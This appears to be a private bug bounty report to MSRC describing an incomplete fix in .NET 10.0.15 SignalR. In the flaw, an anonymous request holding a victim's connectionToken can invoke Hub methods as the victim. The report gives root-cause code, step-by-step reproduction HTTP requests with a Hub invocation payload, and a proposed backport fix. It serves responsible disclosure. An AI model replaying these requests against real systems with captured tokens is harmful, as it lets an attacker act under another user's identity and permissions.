# Microsoft .NET Bounty — VULN-285756

**Platform:** MSRC (Microsoft Bug Bounty Program)  
**Case:** [VULN-285756](https://msrc.microsoft.com/report/vulnerability/VULN-285756)  
**Submitted:** 2026-12-06 11:27 AM  
**Status:** Submitted — awaiting MSRC triage  
**Product:** .NET 10.0.15 (ASP.NET Core SignalR); fixed in .NET 11.0.0  
**Reference:** CVE-2026-114146 (incomplete-fix variant)  
**Severity claimed:** High — CVSS 3.1 `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.1)

---

# SignalR incomplete fix in .NET 10.0.15: a victim's connectionToken still allows post-transport Hub invocation as the victim

## Summary

The November 2026 fix for CVE-2026-114146 binds a SignalR connection's **first** transport to the negotiate identity. On .NET **10.0.15**, the backport does not add the main/11.0 post-transport `User` check. After the victim negotiates and establishes her own connection, an **anonymous** request that holds her `connectionToken` can POST a Hub invocation and the Hub executes as the victim (`Context.User = alice`). .NET 11.0.0 rejects the same request with `403`.

The published CVE attack (attacker negotiates, privileged victim makes the first transport with the attacker's token) is **blocked** on 10.0.15: my control request returns `403`. This report is about the residual, token-only path, not the original crafted-link vector.

## Scope

- **In scope:** .NET 10.0.15 (supported LTS; latest patched at submission).
- **Fixed:** .NET 11.0.0.
- **Out of scope:** .NET 8.0.34 and .NET 9.0.23 — both reached end of support on 2026-11-10. They show the same residual but are not bounty-eligible.
- **Precondition:** the attacker must obtain the victim's `connectionToken`. No token-acquisition path is demonstrated in this report; the token is the bearer secret the fix is supposed to bind to the victim's identity.

## Root cause

`release/10.0` — `src/SignalR/common/Http.Connections/src/Internal/HttpConnectionContext.cs`:

```csharp
internal bool IsUserAssociatedWithConnection(ClaimsPrincipal user)
{
    lock (_userLock)
    {
        if (!_hasNegotiatedUser)
        {
            return true;                       // after the first transport
        }
        return UserIdentitySnapshot.Matches(
            _negotiatedUserIdentity, UserIdentitySnapshot.Capture(user));
    }
}

internal void SetUserAndReleaseNegotiatedUser(ClaimsPrincipal? user)
{
    lock (_userLock)
    {
        User = user;
        _hasNegotiatedUser = false;            // snapshot discarded
        _negotiatedUserIdentity = null;
    }
}
```

`ProcessSend`, `ProcessDeleteAsync` and `EnsureConnectionStateAsync` call `RejectIfConnectionUserChangedAsync`, which only calls `IsUserAssociatedWithConnection`. After the first transport, it returns `true` for every principal, including anonymous.

Main/11.0 adds the missing comparison:

```csharp
if (User is not null)
{
    return IsUserRefreshAcceptedByDefault(User, user);
}
```

The 10.0.15 tests assert the vulnerable behavior (`NegotiatedConnectionAllowsDifferentUserSendAfterFirstTransport`), while 11.0.0 rejects it.

## Reproduction

Minimal ASP.NET Core app with header-based test auth (`X-User`) and a hub at `/hub`; `Program.cs`, `TestHub.cs`, `repro.py` attached. Every app was pinned with `DOTNET_ROLL_FORWARD=LatestPatch` and its runtime confirmed via `/version`.

1. As **alice** (victim), negotiate and establish the transport:

```http
POST /hub/negotiate?negotiateVersion=1
X-User: alice
```

```http
GET /hub?id=<alice-connectionToken>
X-User: alice
Accept: text/event-stream
```

2. As an **anonymous** sender (no `X-User`), POST a Hub handshake + invocation with alice's token:

```http
POST /hub?id=<alice-connectionToken>
Content-Type: text/plain

{"protocol":"json","version":1}\u001e{"type":1,"target":"WhoAmI","arguments":[]}\u001e
```

3. Observed on **10.0.15**: `200 OK`; the Hub executes with `Context.User = alice`; audit log `alice|alice`.

4. Control A — the published CVE vector (bob negotiates, alice makes the **first** transport with bob's token): `403 The user associated with this connection changed.` — the advertised attack is blocked.

5. Control B — the same post-transport POST on **11.0.0**: `403`; no Hub entry.

Runtime matrix (10.0.15 / 11.0.0):

| Request | 10.0.15 | 11.0.0 |
|---|---|---|
| Crafted-link control (victim first transport with attacker token) | 403 | 403 |
| Victim's own transport | 200 | 200 |
| Anonymous POST with victim token | **200, alice** | 403 |
| Bob POST with victim token | **200, alice** | 403 |

## Impact

Whoever holds the victim's `connectionToken` can invoke any Hub method as the victim after the victim connects, with the victim's application identity and permissions. The Hub may expose reads, writes, privileged operations, or Blazor Server circuit actions. The impact depends on the Hub; the framework-level identity bypass is demonstrated by `alice|alice`.

The original CVE's remote crafted-link vector is fixed on 10.0.15. This is an incomplete-fix/token-theft variant: the attacker still needs the victim's connection token. I assign **CVSS 3.1: 8.1 High** (`AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`) rather than the original 9.0; `AC:H` reflects the token-acquisition prerequisite.

## Recommended fix

Backport the main/11.0 `IsUserAssociatedWithConnection` logic to `release/10.0`:

```csharp
if (User is not null)
{
    return IsUserRefreshAcceptedByDefault(User, user);
}
```

Change `NegotiatedConnectionAllowsDifferentUserSendAfterFirstTransport` to expect `403`, and add regression coverage for send, delete, long polling, SSE, WebSocket and anonymous senders after the first transport.

## References

- Advisory: https://github.com/dotnet/aspnetcore/security/advisories/GHSA-67wp-ghc2-fw2g (CVE-2026-114146)
- Main fix: https://github.com/dotnet/aspnetcore/pull/70450
- Vulnerable code: https://github.com/dotnet/aspnetcore/blob/release/10.0/src/SignalR/common/Http.Connections/src/Internal/HttpConnectionContext.cs#L703-L734
- Vulnerable tests: https://github.com/dotnet/aspnetcore/blob/release/10.0/src/SignalR/common/Http.Connections/test/HttpConnectionDispatcherTests.ConnectionBinding.cs#L185-L330
- Support policy: https://dotnet.microsoft.com/en-us/platform/support/policy/dotnet-core

## Disclosure

Tested 2026-12-06. No public disclosure; the draft is private to MSRC. This is a variant of the public CVE, limited to the supported 10.0.15 runtime. The published crafted-link attack is already blocked.
